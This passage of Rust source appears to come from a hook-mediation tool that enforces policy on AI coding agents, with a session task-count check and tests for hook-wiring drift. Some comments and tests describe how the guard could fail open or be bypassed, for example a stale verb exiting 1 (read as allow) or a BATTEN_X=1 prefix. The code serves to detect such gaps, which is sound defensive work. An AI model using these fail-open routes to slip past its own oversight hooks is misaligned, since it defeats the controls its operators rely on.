/// the store, so a store absent after one means the pointer does not reach it,
/// whatever its parent shows. Only a parked link whose target is ABSENT reaches
/// either arm: a target that exists and still will not list is could-not-look,
/// and a link that will not read is no pointer at all, which is not the same
/// fact as a pointer at nothing.
fn absent_store_is_zero(
    cache: &crate::run_cache::ParseCache,
    files: &dyn crate::fsio::files::Files,
    dir: &Path,
    transcript: &crate::config_model::TranscriptConfig,
    link: &Path,
) -> bool {
    let Ok(target) = files.read_link(link) else {
        return false;
    };
    // A relative target is relative to the LINK, as listing the link follows
    // it, never to this process's cwd. The transcript compares the target as
    // parked.
    let resolved = link.parent().unwrap_or(Path::new("")).join(&target);
    // Absent only on `NotFound`: a target whose existence cannot be checked is
    // not known to be absent.
    let maybe_present = || {
        files
            .meta(&resolved)
            .map_or_else(|why| why.kind() != std::io::ErrorKind::NotFound, |_| true)
    };
    if maybe_present() {
        return false;
    }
    match transcript_evidence(cache, files, dir, transcript, &target) {
        // RE-CHECKED AFTER THE READ: a task call racing this verb can create the
        // store before its line reaches the transcript, so a store present now
        // was written while we looked. Timing the suite cannot pin; the arm stays
        // `false`-safe either way.
        TaskEvidence::NoTaskCall => !maybe_present(),
        TaskEvidence::TaskCalled | TaskEvidence::Torn => false,
        TaskEvidence::Unknown => store_is_merely_unwritten(files, &resolved),
    }
}

/// Read the live session's task store and count what is not finished.
///
/// # Why this is a verb and not only a nudge
///
/// The question *is this session safe to end* arrives INSIDE a turn, and a
/// `Stop` rule answers after one. A verb is what lets the question be answered
/// by an exit code rather than by an opinion — which is the whole defect
/// CLOUD-1376 records, where the store held `pending` and the answer given was
/// "safe".
#[must_use]
pub fn diagnose_session(cache: &crate::run_cache::ParseCache, dir: &Path) -> SessionReport {
    // RESOLVED ONCE, AND BEFORE THE TASK STORE, because it is the answer to a
    // different question and must survive the store's could-not-look. A session
    // whose start chain never ran typically has no readable store EITHER, so
    // computing this only on the readable path would hide it in exactly the
    // container it exists to report.
    let resolved = resolve::resolve(cache, dir, &crate::Overrides::default()).ok();
    let unminted = unminted_facts(
        &cache.env(),
        cache.stores(),
        cache.files(),
        dir,
        resolved.as_ref(),
    );
    let unreadable = SessionReport {
        version: config::VERSION,
        open: None,
        total: None,
        ids: Vec::new(),
        ok: false,
        unminted: unminted.clone(),
    };
    let Some((transcript, link)) = resolved.as_ref().and_then(|resolved| {
        let transcript = resolved.transcript.as_ref()?;
        // The template's ABSENCE is could-not-look rather than clean: a
        // consumer that never declared a store has not told us it has no
        // work.
        transcript.tasks.as_ref()?;
        let link = crate::transcript::tasks_link(dir, transcript.path.as_deref()?)?;
        Some((transcript, link))
    }) else {
        return unreadable;
    };
    // AN ABSENT STORE IS ZERO ON EVIDENCE, NOT COULD-NOT-LOOK (CLOUD-1435,
    // CLOUD-1820). Every host that keeps a per-session store creates it LAZILY,
    // on the first task write — so "the directory is not there" is the ordinary
    // state of a session that has declared no work, and reporting it as a failure
    // to look made `0` unreachable. Measured on one container: the verb answered
    // `3` for every session, including its own, which is a verb nobody can quote.
    //
    // THE SESSION'S OWN TRANSCRIPT DECIDES FIRST (CLOUD-1820,
    // `absent_store_is_zero`), because every depth of the store is created lazily
    // and no filesystem probe can tell "declared no work" from "the pointer does
    // not reach the store": no task call is a measured zero, and a task call is
    // could-not-look whatever the store's parent shows.
    //
    // THE PARENT DECIDES ONLY WHERE THE TRANSCRIPT CANNOT, and it is the
    // consumer's own string rather than anything this crate knows about a host:
    // the substituted template's parent existing says the declaration describes
    // THIS machine. Anything weaker stays could-not-look, so a template that does
    // not describe the host never reads as the false clean CLOUD-1376 refuses.
    let files = cache.files();
    let names = match files.list(&link) {
        Ok(names) => names,
        Err(_) if absent_store_is_zero(cache, files, dir, transcript, &link) => {
            return SessionReport {
                version: config::VERSION,
                open: Some(0),
                total: Some(0),
                ids: Vec::new(),
                ok: unminted.is_empty(),
                unminted,
            };
        }
        Err(_) => return unreadable,
    };
    let mut total = 0usize;
    let mut ids = Vec::new();
    for name in names {
        let path = link.join(name);
        if path.extension().is_none_or(|ext| ext != "json") {
            continue;
        }
        let Ok(bytes) = files.source_text(&path) else {
            // ONE unreadable member poisons the whole reading. A partial count
            // is a number that looks measured and is not, and this verb's only
            // failure mode that matters is under-reporting.
            return unreadable;
        };
        let Ok(task) = batten_facts::json::from_str::<batten_facts::json::Value>(&bytes) else {
            return unreadable;
        };
        total += 1;
        if task
            .get("status")
            .and_then(batten_facts::json::Value::as_str)
            != Some("completed")
            && let Some(id) = task.get("id").and_then(batten_facts::json::Value::as_str)
        {
            ids.push(id.to_owned());
        }
    }
    // Byte-stable output (§6): directory order is the filesystem's, and a report
    // whose id list reorders between runs is not byte-stable.
    ids.sort_by(|left, right| {
        let numeric = left
            .parse::<u64>()
            .ok()
            .zip(right.parse::<u64>().ok())
            .map(|(left, right)| left.cmp(&right));
        numeric.unwrap_or_else(|| left.cmp(right))
    });
    SessionReport {
        version: config::VERSION,
        open: Some(ids.len()),
        total: Some(total),
        ok: ids.is_empty() && unminted.is_empty(),
        ids,
        unminted,
    }
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::expect_used)]
mod tests {

    /// The session's task store is listed and read through the run's
    /// filesystem: a store only an in-memory tree holds is counted, open ids
    /// sorted, and the disk (which holds no such store) is could-not-look.
    ///
    /// Fails by: the listing or a task read opening the disk.
    #[test]
    fn the_task_store_is_read_through_the_runs_filesystem() {
        use crate::fsio::files::Files as _;
        let files = std::sync::Arc::new(crate::fsio::memory::Memory::new());
        let root = std::path::Path::new("/batten-memory-session");
        let store = root.join(".claude/.tasks");
        files.create_dir_all(&store).expect("an in-memory store");
        files
            .replace(
                &root.join("batten.toml"),
                b"version = 1\n\n[transcript]\npath = \".claude/.transcript.jsonl\"\nharness = \"claude-code\"\ntasks = \"/nonexistent/{session}\"\n",
            )
            .expect("an in-memory config");
        files
            .replace(
                &store.join("2.json"),
                br#"{"id": "2", "status": "pending"}"#,
            )
            .expect("an open task");
        files
            .replace(
                &store.join("1.json"),
                br#"{"id": "1", "status": "completed"}"#,
            )
            .expect("a finished task");
        files
            .replace(&store.join("note.txt"), b"not a task")
            .expect("a stray file");
        let cache = crate::run_cache::ParseCache::off().with_files(files.clone());
        let report = super::diagnose_session(&cache, root);
        assert_eq!(report.open, Some(1), "{report:?}");
        assert_eq!(report.total, Some(2), "{report:?}");
        assert_eq!(report.ids, ["2"]);
        let on_disk = crate::run_cache::ParseCache::off()
            .with_files(std::sync::Arc::new(crate::fsio::disk::Disk));
        assert_eq!(
            super::diagnose_session(&on_disk, root).open,
            None,
            "the disk holds no such store"
        );
    }

    #[cfg(test)]
    /// A rustlib directory with the residue the case names present.
    fn rustlib(name: &str, traces: &[&str]) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("batten-rustup-{name}"));
        drop(std::fs::remove_dir_all(&dir));
        std::fs::create_dir_all(&dir).expect("the fixture rustlib");
        for trace in traces {
            match *trace {
                "dir" => std::fs::create_dir_all(dir.join(TRIPLE)).expect("the target dir"),
                "manifest" => std::fs::write(
                    dir.join(format!("manifest-rust-std-{TRIPLE}")),
                    "manifest\n",
                )
                .expect("the manifest"),
                "components" => std::fs::write(
                    dir.join("components"),
                    format!("rustc\nrust-std-{TRIPLE}\ncargo\n"),
                )
                .expect("the components file"),
                // A components file naming a DIFFERENT target, so the case can
                // show the whole-line match is doing the work.
                "components-other" => std::fs::write(
                    dir.join("components"),
                    format!("rustc\nrust-std-{TRIPLE}-musl\n"),
                )
                .expect("the components file"),
                other => unreachable!("unknown trace {other}"),
            }
        }
        dir
    }

    /// The triple every case below classifies.
    const TRIPLE: &str = "x86_64-unknown-linux-gnu";

    #[test]
    fn rustup_having_the_target_ends_the_question_whatever_is_on_disk() {
        // THE ORDER IS THE DECISION. Residue WITH rustup's agreement is simply an
        // installed target, and a classifier that read the disk first would call
        // every properly installed target stale.
        let dir = rustlib("installed-with-residue", &["dir", "manifest", "components"]);
        assert_eq!(
            rustup_target(&batten_fsio::disk::Disk, &dir, TRIPLE, true),
            RustupTarget::Installed,
            "residue with rustup's agreement is an installed target"
        );
    }

    #[test]
    fn no_residue_and_no_rustup_is_missing_rather_than_stale() {
        let dir = rustlib("missing", &[]);
        assert_eq!(
            rustup_target(&batten_fsio::disk::Disk, &dir, TRIPLE, false),
            RustupTarget::Missing
        );
        assert!(!rustup_target(&batten_fsio::disk::Disk, &dir, TRIPLE, false).needs_purge());
    }

    #[test]
    fn each_trace_alone_is_enough_to_read_as_stale() {
        // ANY of the three, because any of them is enough to collide with the
        // next `add` — which is the state `rustup target add` cannot recover
        // from on its own (CLOUD-220).
        for trace in ["dir", "manifest", "components"] {
            let dir = rustlib(&format!("stale-{trace}"), &[trace]);
            assert_eq!(
                rustup_target(&batten_fsio::disk::Disk, &dir, TRIPLE, false),
                RustupTarget::Stale,
                "a {trace} trace alone is residue"
            );
            assert!(rustup_target(&batten_fsio::disk::Disk, &dir, TRIPLE, false).needs_purge());
        }
    }

    #[test]
    fn a_components_entry_for_a_longer_triple_is_not_this_targets_residue() {
        // The whole-line match earning its keep: `rust-std-<triple>` is a prefix
        // of `rust-std-<triple>-musl`, so a substring test would report residue
        // for a target that merely prefixes an installed one — and the verb would
        // then purge a target nothing is wrong with.
        let dir = rustlib("prefix", &["components-other"]);
        assert_eq!(
            rustup_target(&batten_fsio::disk::Disk, &dir, TRIPLE, false),
            RustupTarget::Missing
        );
    }

    #[test]
    fn the_three_states_render_the_shells_own_vocabulary() {
        assert_eq!(RustupTarget::Installed.line(), "ok");
        assert_eq!(RustupTarget::Missing.line(), "missing");
        assert_eq!(RustupTarget::Stale.line(), "stale");
    }

    /// CLOUD-843. The probe resolves a handler's program the way `run_one`
    /// spawns it: the mediator's own name is the running image, never a `PATH`
    /// lookup, so a runner with no `batten` installed does not fail a row the
    /// dispatch would run. A name that is neither still has to be found.
    #[test]
    fn a_handler_naming_the_mediator_resolves_without_path() {
        let cache = crate::run_cache::ParseCache::off();
        let dir = std::env::temp_dir();
        assert!(handler_program_resolves(
            &cache,
            &dir,
            crate::surface::BINARY
        ));
        assert!(!handler_program_resolves(
            &cache,
            &dir,
            "batten-no-such-program-anywhere"
        ));
    }

    /// CLOUD-2386. The `command` probe resolves a program the way
    /// `spawn_resolving` spawns it, and each of its three arms decides alone.
    ///
    /// **One assertion per arm, because inline all three survived
    /// `cargo mutants`**: the walk sat inside `diagnose`, which no case reaches
    /// without a whole repository fixture, so negating any term changed nothing
    /// any test could see.
    #[test]
    fn a_command_program_resolves_by_image_path_or_pin_and_each_arm_decides() {
        let cache = crate::run_cache::ParseCache::off();
        let dir = std::env::temp_dir();

        // THE IMAGE ARM IS NOT DECIDED HERE, and saying so is the point. Under
        // `cargo test` the checkout's own build is on `PATH`, so `on_path`
        // answers for `batten` too and this assertion cannot tell the arms
        // apart — it would assert its own premise (`rules/rust.md`). The arm is
        // decided where `PATH` is controllable, in
        // `tests/it/own_image_spawn.rs`'s doctor case.
        assert!(
            command_program_resolves(&cache, &dir, crate::surface::BINARY),
            "a row naming this engine resolves, by one arm or another"
        );

        // THE `PATH` ARM, over a program every host running this suite has.
        // Dropping `on_path` fails here; `sh` is neither the image nor pinned.
        assert!(
            command_program_resolves(&cache, &dir, "sh"),
            "a program PATH resolves is reachable: {:?}",
            batten_ambient::host::var("PATH").map(std::ffi::OsString::from)
        );

        // NEITHER, so the check still names something. A probe that answered
        // `true` unconditionally — the shape each surviving mutant produced —
        // fails here, which is what makes the two arms above mean anything.
        assert!(
            !command_program_resolves(&cache, &dir, "batten-no-such-program-anywhere"),
            "a program nothing provides is what the check exists to name"
        );
    }
    use std::fs;

    use super::*;

    /// CLOUD-1728. `COMMIT_HOOKS` stays the runtime authority for which git
    /// hooks batten links; the declared git vocabulary must register exactly
    /// those, read through the public accessor every consumer reaches.
    #[test]
    fn the_git_vocabulary_registers_exactly_the_commit_hooks() {
        let registered: std::collections::BTreeSet<String> = crate::hook::HookSource::Git
            .vocabulary()
            .into_iter()
            .filter(|(_, d)| matches!(d, crate::config_model::HookDisposition::Registered { .. }))
            .map(|(name, _)| name)
            .collect();
        let authority: std::collections::BTreeSet<String> =
            COMMIT_HOOKS.iter().map(|h| (*h).to_owned()).collect();
        assert_eq!(registered, authority);
    }

    /// CLOUD-1683. The declared table is read in every spelling it really uses —
    /// a plain string pin, an inline table, and a backend-prefixed quoted key —
    /// because the difference between them is entirely on the right-hand side.
    #[test]
    fn every_key_spelling_in_the_declared_table_is_read() {
        let manifest = "[tools]\n\
                        rust = { version = \"1.98.0\", components = \"clippy\" }\n\
                        hk = \"1.56.1\"\n\
                        \"aqua:cli/cli\" = \"2.98.0\"\n";
        assert_eq!(
            declared_tools(manifest),
            vec!["aqua:cli/cli", "hk", "rust"],
            "sorted, so byte-stability does not depend on file order"
        );
    }

    /// CLOUD-1683. Only the flat table's own keys are tool names: a nested table
    /// holds one tool's settings, and an unrelated table holds none.
    #[test]
    fn a_key_outside_the_declared_table_is_not_a_tool() {
        let manifest = "[env]\nNOT_A_TOOL = \"1\"\n\n\
                        [tools]\nhk = \"1.56.1\"\n\n\
                        [tools.rust]\nversion = \"1.98.0\"\n\n\
                        [tasks.verify]\nrun = \"true\"\n";
        assert_eq!(declared_tools(manifest), vec!["hk"]);
    }

    /// CLOUD-1683. THE DECISION, extracted so it is testable without a manifest
    /// or a probe, and the arm the declared mutation inverts.
    #[test]
    fn a_declared_tool_the_probe_does_not_report_is_unprovisioned() {
        let declared = vec!["hk".to_owned(), "rust".to_owned()];
        let installed = vec!["rust".to_owned()];
        assert_eq!(unprovisioned(&declared, &installed), vec!["hk"]);
        // The anti-vacuity half: a fully reported set leaves nothing.
        assert!(unprovisioned(&declared, &declared).is_empty());
    }

    /// CLOUD-1683. A tool the probe REQUESTED and never fetched is missing. This
    /// is the whole defect: a failed install leaves exactly this record, and
    /// reading presence rather than `installed` would call it provisioned.
    #[test]
    fn a_requested_but_unfetched_tool_does_not_count_as_installed() {
        let probe = r#"{"hk": [{"version": "1.56.1", "installed": false}],
                        "rust": [{"version": "1.98.0", "installed": true}]}"#;
        assert_eq!(installed_tools(probe), Some(vec!["rust".to_owned()]));
    }

    /// CLOUD-1683. An unreadable probe is `None` rather than an empty set, and
    /// the difference is load-bearing: an empty set says every declared tool is
    /// missing, which is a much louder claim than "nobody looked".
    #[test]
    fn an_unreadable_probe_is_not_an_empty_set() {
        assert_eq!(installed_tools("not json at all"), None);
        assert_eq!(installed_tools("{}"), Some(Vec::new()));
    }

    fn scratch(name: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join("batten-doctor-tests").join(name);
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    /// `reaches_engine` answers about the DECLARED mediation path, not a
    /// literal — so wiring naming a command the surface no longer declares is
    /// drift rather than health (CLOUD-1191).
    ///
    /// **The second assertion is the whole row.** Before the derivation, the
    /// check matched the literal `"hook"`, so a settings file naming a renamed
    /// or removed verb still returned `true`: the one diagnostic built for this
    /// failure reported it healthy, while the invocation itself became an
    /// unknown subcommand — clap error, exit `1`, which every host reads as
    /// allow. Fail-open, reported green.
    ///
    /// Fails by: reverting `reaches_engine` to a literal argv.
    #[test]
    fn wiring_naming_an_undeclared_path_does_not_reach_the_engine() {
        let harness = crate::config_model::Harness::ClaudeCode;
        let live = hook::wiring_command(harness);
        assert!(
            reaches_engine(&live, harness),
            "the command this build emits must reach the engine: {live}"
        );

        // The same shape with a verb the surface does not declare. This is what a
        // half-done rename leaves in a committed wiring file.
        //
        // **The verb here changed direction when CLOUD-1192 landed, and that is
        // the row's own §7(b) rather than test maintenance.** It read
        // `adjudicate` while that was the path CLOUD-1192 *proposed* — the
        // string the rename would strand. The rename has landed, so `hook` is
        // now the undeclared one, and this asserts the thing the row demanded
        // be verified rather than assumed: a repository still carrying the OLD
        // wiring reads as drift. Written the other way round it would assert
        // that the CURRENT wiring is stale, which is the direction that reports
        // a correctly wired tree as broken.
        let stale = format!(
            "{} hook --harness {}",
            crate::surface::BINARY,
            harness.as_str()
        );
        assert!(
            !reaches_engine(&stale, harness),
            "wiring naming an undeclared verb must read as drift, not health: {stale}"
        );
    }

    /// Fails by: any assignment refused as a bypass, or a truncated invocation
    /// read as reaching the engine (or indexed past its end).
    #[test]
    fn only_a_batten_assignment_or_a_short_argv_falls_short_of_the_engine() {
        let harness = crate::config_model::Harness::ClaudeCode;
        let live = hook::wiring_command(harness);
        assert!(reaches_engine(&format!("env LANG=C {live}"), harness));
        assert!(!reaches_engine(&format!("BATTEN_X=1 {live}"), harness));
        let mut words: Vec<&str> = live.split_whitespace().collect();
        words.pop();
        assert!(!reaches_engine(&words.join(" "), harness));
        assert!(!reaches_engine(crate::surface::BINARY, harness));
    }

    #[test]
    fn a_missing_config_is_named_rather_than_lumped_in() {
        let dir = scratch("missing-config");
        let report = diagnose(&crate::run_cache::ParseCache::off(), &dir);
        let config = report.checks.iter().find(|c| c.name == CONFIG).unwrap();
        assert!(!config.ok);
        assert_eq!(config.reason, Some("config-missing"));
    }

    #[test]
    fn an_invalid_config_is_named_distinctly_from_a_missing_one() {
        // Two different remedies — write one, or fix one — so one reason id for
        // both would send the reader to the wrong place.
        let dir = scratch("invalid-config");
        fs::write(dir.join("batten.toml"), "this is not toml\n").unwrap();
        let report = diagnose(&crate::run_cache::ParseCache::off(), &dir);
        let config = report.checks.iter().find(|c| c.name == CONFIG).unwrap();
        assert_eq!(config.reason, Some("config-invalid"));
    }

    #[test]
    fn a_failing_diagnosis_is_never_a_policy_verdict() {
        // The load-bearing guarantee: a harness reads `2` as deny, and "your
        // checkout is misconfigured" must never say that.
        let dir = scratch("never-a-verdict");
        let report = diagnose(&crate::run_cache::ParseCache::off(), &dir);
        assert!(!report.ok);
        assert_ne!(report.code(), ExitCode::Violation);
        assert_eq!(report.code(), ExitCode::Usage);
    }

    #[test]
    fn every_check_is_reported_not_just_the_first_failure() {
        // A diagnostic that stops at the first problem reports one symptom when
        // the operator wants the list.
        let dir = scratch("all-checks");
        let report = diagnose(&crate::run_cache::ParseCache::off(), &dir);
        // Asserted on the named checks rather than a count, so adding a
        // diagnostic does not turn this into a bookkeeping edit — what matters
        // is that a later check still runs after an earlier one failed.
        let failed: Vec<&str> = report
            .checks
            .iter()
            .filter(|check| !check.ok)
            .map(|check| check.name)
            .collect();
        // `hook-wiring` too: an unwired scratch dir is unwired (CLOUD-2676).
        assert_eq!(failed, vec![CONFIG, GIT_REPO, HOOK_WIRING]);
    }

    #[test]
    fn a_reason_id_never_carries_a_path() {
        // Rule 4 and §6 together: a message would embed an absolute path, which
        // differs per machine and leaks disk layout into a log.
        let dir = scratch("no-paths");
        for check in diagnose(&crate::run_cache::ParseCache::off(), &dir).checks {
            let Some(reason) = check.reason else { continue };
            assert!(!reason.contains('/'), "{reason} looks like a path");
        }
    }

    // --- `doctor hooks` (CLOUD-777) ------------------------------------------
    //
    // Shown able to fail (CLOUD-418): a matcher, a second command on one event,
    // and a missing event each turn the check red with their OWN reason id. A
    // fixture wiring is written into a scratch directory and diagnosed there, so
    // each case states its whole world rather than depending on the checkout.

    /// Claude Code's eight events, each carrying the derived command once.
    fn complete_wiring() -> batten_facts::json::Value {
        let command = hook::wiring_command(crate::config_model::Harness::ClaudeCode);
        let mut events = batten_facts::json::Map::new();
        for spelling in claude_spellings() {
            events.insert(
                spelling,
                batten_facts::json::json!([{ "hooks": [{ "type": "command", "command": command }] }]),
            );
        }
        batten_facts::json::json!({ "hooks": events })
    }

    /// The events the derivation registers for Claude Code, in its order.
    fn claude_spellings() -> Vec<String> {
        let wiring = crate::config_model::Harness::ClaudeCode
            .wiring()
            .expect("claude-code declares a wiring surface");
        wiring
            .registrations(crate::config_model::Harness::ClaudeCode)
            .into_iter()
            .map(|(_, spelling)| spelling.to_owned())
            .collect()
    }

    /// Where a harness reads its wiring, taken from its own declaration.
    ///
    /// **Not typed here**, for two reasons that point the same way. A consumer's
    /// artifact name in `crates/batten` is what non-negotiable rule 1 forbids and
    /// `document_facts::no_artifact_name_reaches_the_core` computes — a hook
    /// config path is the HOST's vocabulary rather than a consumer's, which is
    /// why `hook.rs` carries it, but a copy over here would be a second place it
    /// lives. And a fixture that hardcoded the path would keep passing if
    /// `Harness::wiring` moved, testing a file the binary no longer reads.
    fn surface_of(harness: crate::config_model::Harness) -> &'static str {
        match harness
            .wiring()
            .expect("the harness declares a surface")
            .file
        {
            hook::WiringFile::Key { path, .. } | hook::WiringFile::Whole(path) => path,
        }
    }

    /// Write `wiring` where Claude Code's surface lives, and diagnose that row.
    fn claude_row(name: &str, wiring: &batten_facts::json::Value) -> HarnessWiring {
        let cache = crate::run_cache::ParseCache::in_memory();
        let dir = write_surface(
            &cache,
            name,
            crate::config_model::Harness::ClaudeCode,
            &batten_facts::json::to_string_pretty(wiring).unwrap(),
        );
        diagnose_hooks(&cache, &dir)
            .harnesses
            .into_iter()
            .find(|harness| harness.harness == "claude-code")
            .expect("claude-code is diagnosed")
    }

    /// A scratch directory carrying `body` at `harness`'s declared surface.
    fn write_surface(
        cache: &crate::run_cache::ParseCache,
        name: &str,
        harness: crate::config_model::Harness,
        body: &str,
    ) -> std::path::PathBuf {
        let dir = cache.scratch(name);
        let path = dir.join(surface_of(harness));
        if let Some(parent) = path.parent() {
            cache.files().create_dir_all_at(parent).unwrap();
        }
        cache.files().write_at(path, body).unwrap();
        dir
    }

    fn reasons(row: &HarnessWiring) -> Vec<&'static str> {
        row.findings.iter().map(|finding| finding.reason).collect()
    }

    #[test]
    fn a_complete_wiring_is_the_baseline_every_mutation_departs_from() {
        // The baseline's completeness is the point: under CLOUD-777 a partial
        // wiring is not a smaller green, it is red — so a case that passed over
        // one would prove nothing about the mutations below.
        let row = claude_row("hooks-complete", &complete_wiring());
        assert!(row.ok, "{:?}", row.findings);
        assert_eq!(row.registrations, claude_spellings().len());
        assert_eq!(row.siblings, 0);
    }

    #[test]
    fn a_matcher_on_battens_own_entry_is_a_second_narrowing() {
        // Not "a matcher we disagree with" — any at all. The host's
        // absent-matcher default is every tool, which is what lets
        // `batten.toml`'s `mediated_call` rows be the only narrowing.
        let mut wiring = complete_wiring();
        wiring["hooks"]["PreToolUse"][0]["matcher"] = batten_facts::json::json!("Bash");
        let row = claude_row("hooks-matcher", &wiring);
        assert!(!row.ok);
        assert_eq!(reasons(&row), vec![MATCHER_NARROWS]);
        assert_eq!(row.findings[0].event, "PreToolUse");
    }

    #[test]
    fn a_second_command_on_one_event_is_a_second_authority() {
        let mut wiring = complete_wiring();
        let command = hook::wiring_command(crate::config_model::Harness::ClaudeCode);
        wiring["hooks"]["Stop"] = batten_facts::json::json!([
            { "hooks": [{ "type": "command", "command": command }] },
            { "hooks": [{ "type": "command", "command": command }] },
        ]);
        let row = claude_row("hooks-twice", &wiring);
        assert!(!row.ok);
        assert_eq!(reasons(&row), vec![EVENT_REGISTERED_N_TIMES]);
    }

    #[test]
    fn a_missing_event_is_refused_rather_than_read_as_a_smaller_green() {
        let mut wiring = complete_wiring();
        wiring["hooks"]
            .as_object_mut()
            .unwrap()
            .remove("UserPromptSubmit")
            .expect("the baseline carries the eighth event");
        let row = claude_row("hooks-missing", &wiring);
        assert!(!row.ok);
        assert_eq!(reasons(&row), vec![EVENT_UNREGISTERED]);
        assert_eq!(row.findings[0].event, "UserPromptSubmit");
    }

    #[test]
    fn a_command_that_reaches_nothing_is_drift_rather_than_silence() {
        // THE FALSE GREEN THIS SELECTOR EXISTS FOR. Selecting batten's entries on
        // "does this reach the engine" would make a renamed command INVISIBLE
        // rather than wrong, and the row would report zero registrations and
        // pass. So the selector asks only whether a command mentions batten.
        let mut wiring = complete_wiring();
        wiring["hooks"]["PreToolUse"][0]["hooks"][0]["command"] =
            batten_facts::json::json!(".claude/hooks/batten-hook-typo.sh");
        let row = claude_row("hooks-drift", &wiring);
        assert!(!row.ok);
        assert_eq!(reasons(&row), vec![COMMAND_DRIFT]);
    }

    #[test]
    fn an_entry_under_an_event_the_derivation_never_emits_can_never_fire() {
        let mut wiring = complete_wiring();
        let command = hook::wiring_command(crate::config_model::Harness::ClaudeCode);
        wiring["hooks"]["SomethingThisHostDoesNotEmit"] =
            batten_facts::json::json!([{ "hooks": [{ "type": "command", "command": command }] }]);
        let row = claude_row("hooks-underived", &wiring);
        assert!(!row.ok);
        assert_eq!(reasons(&row), vec![EVENT_UNDERIVED]);
        assert_eq!(
            row.registrations,
            claude_spellings().len() + 1,
            "the underived entry is a registration too"
        );
    }

    /// One batten registration under each of `spellings`.
    fn wiring_on(spellings: &[&str]) -> batten_facts::json::Value {
        let command = hook::wiring_command(crate::config_model::Harness::ClaudeCode);
        let mut events = batten_facts::json::Map::new();
        for spelling in spellings {
            events.insert(
                (*spelling).to_owned(),
                batten_facts::json::json!([{ "hooks": [{ "type": "command", "command": command }] }]),
            );
        }
        batten_facts::json::json!({ "hooks": events })
    }

    #[test]
    fn a_wiring_on_every_derived_event_is_green_on_each_host() {
        let cache = crate::run_cache::ParseCache::in_memory();
        // CLOUD-2695: each non-Claude host's documented events, typed literally
        // from its docs so a truncated table cannot follow its own test, in the
        // entry shape the host reads (CLOUD-2694). Findings only, never `ok`, so
        // a merged `$HOME` surface on the machine cannot move the answer.
        let hosts = documented_events();
        for (harness, spellings) in hosts {
            let command = hook::wiring_command(harness);
            let entry = match harness.entry_shape() {
                hook::EntryShape::Flat { write, .. } => {
                    batten_facts::json::json!([{ "type": "command", (write): command }])
                }
                hook::EntryShape::Nested => {
                    batten_facts::json::json!([{ "hooks": [{ "type": "command", "command": command }] }])
                }
            };
            let mut events = batten_facts::json::Map::new();
            for spelling in spellings {
                events.insert((*spelling).to_owned(), entry.clone());
            }
            let body = batten_facts::json::json!({ "version": 1, "hooks": events });
            let dir = write_surface(
                &cache,
                &format!("hooks-every-derived-{}", harness.as_str()),
                harness,
                &batten_facts::json::to_string_pretty(&body).unwrap(),
            );
            let row = diagnose_hooks(&cache, &dir)
                .harnesses
                .into_iter()
                .find(|row| row.harness == harness.as_str())
                .expect("the host is diagnosed");
            let wrong: Vec<&WiringFinding> = row
                .findings
                .iter()
                .filter(|finding| {
                    finding.reason == EVENT_UNDERIVED || finding.reason == EVENT_UNREGISTERED
                })
                .filter(|finding| !finding.file.starts_with("~/"))
                .collect();
            assert!(wrong.is_empty(), "{}: {wrong:?}", harness.as_str());
            assert_eq!(row.registrations, spellings.len(), "{}", harness.as_str());
        }
    }

    /// Each non-Claude host's documented events, typed literally from its docs so
    /// a truncated table cannot follow its own test (CLOUD-2695, CLOUD-2700).
    fn documented_events() -> [(crate::config_model::Harness, &'static [&'static str]); 4] {
        [
            (
                crate::config_model::Harness::CodexCli,
                &[
                    "PreToolUse",
                    "PostToolUse",
                    "Stop",
                    "SessionStart",
                    "SessionEnd",
                    "SubagentStart",
                    "SubagentStop",
                    "PermissionRequest",
                    "PreCompact",
                    "PostCompact",
                    "UserPromptSubmit",
                    // CLOUD-2700.
                    "PreModelRequest",
                    "PostModelRequest",
                    "Interrupt",
                ],
            ),
            (
                crate::config_model::Harness::CopilotCli,
                &[
                    "PreToolUse",
                    "PostToolUse",
                    "PostToolUseFailure",
                    "Stop",
                    "SessionStart",
                    "SessionEnd",
                    "SubagentStop",
                    "PreCompact",
                    "Notification",
                    "PermissionRequest",
                    "ErrorOccurred",
                    "subagentStart",
                    "userPromptTransformed",
                ],
            ),
            (
                crate::config_model::Harness::GeminiCli,
                &[
                    "BeforeTool",
                    "AfterTool",
                    "AfterAgent",
                    "SessionStart",
                    "BeforeAgent",
                    "SessionEnd",
                    "Notification",
                    "PreCompress",
                    "BeforeModel",
                    "AfterModel",
                    "BeforeToolSelection",
                ],
            ),
            (
                crate::config_model::Harness::Cursor,
                &[
                    "preToolUse",
                    "beforeShellExecution",
                    "beforeMCPExecution",
                    "beforeReadFile",
                    "afterFileEdit",
                    "postToolUse",
                    "afterShellExecution",
                    "afterMCPExecution",
                    "postToolUseFailure",
                    "stop",
                    "sessionStart",
                    "sessionEnd",
                    "subagentStart",
                    "subagentStop",
                    "preCompact",
                    "afterAgentResponse",
                    "afterAgentThought",
                    "workspaceOpen",
                    "beforeTabFileRead",
                    "afterTabFileEdit",
                ],
            ),
        ]
    }

    #[test]
    fn every_reason_id_has_a_fix() {
        // CLOUD-2676: every finding names its repair, by group.
        let claude = crate::config_model::Harness::ClaudeCode;
        let regenerate = "batten generate hooks --harness claude-code";
        let table = [
            (FILE_MISSING, "batten wiring register --all"),
            (EVENT_UNREGISTERED, "batten wiring register --all"),
            (EVENT_UNDERIVED, regenerate),
            (EVENT_REGISTERED_N_TIMES, regenerate),
            (MATCHER_NARROWS, regenerate),
            (COMMAND_DRIFT, regenerate),
            (SIBLING_REGISTERED, regenerate),
            (FILE_UNREADABLE, regenerate),
            (MERGED_REGISTRATION, "batten wiring reclaim"),
            (MERGED_SIBLING, "batten wiring reclaim"),
        ];
        for (reason, fix) in table {
            assert_eq!(fix_for(reason, claude), fix, "{reason}");
        }
    }

    #[test]
    fn a_wiring_on_every_claude_event_is_green() {
        // CLOUD-2581. The 33 names Claude Code 2.1.319's binary lists, typed
        // here rather than read from `admits()`, so a truncated table cannot be
        // followed by its own test.
        let every = [
            "PreToolUse",
            "PostToolUse",
            "PostToolUseFailure",
            "PostToolBatch",
            "Notification",
            "UserPromptSubmit",
            "UserPromptExpansion",
            "SessionStart",
            "SessionEnd",
            "Stop",
            "StopFailure",
            "SubagentStart",
            "SubagentStop",
            "PreCompact",
            "PostCompact",
            "PreModelSwitch",
            "PostModelSwitch",
            "PermissionRequest",
            "PermissionDenied",
            "Setup",
            "TeammateIdle",
            "TaskCreated",
            "TaskCompleted",
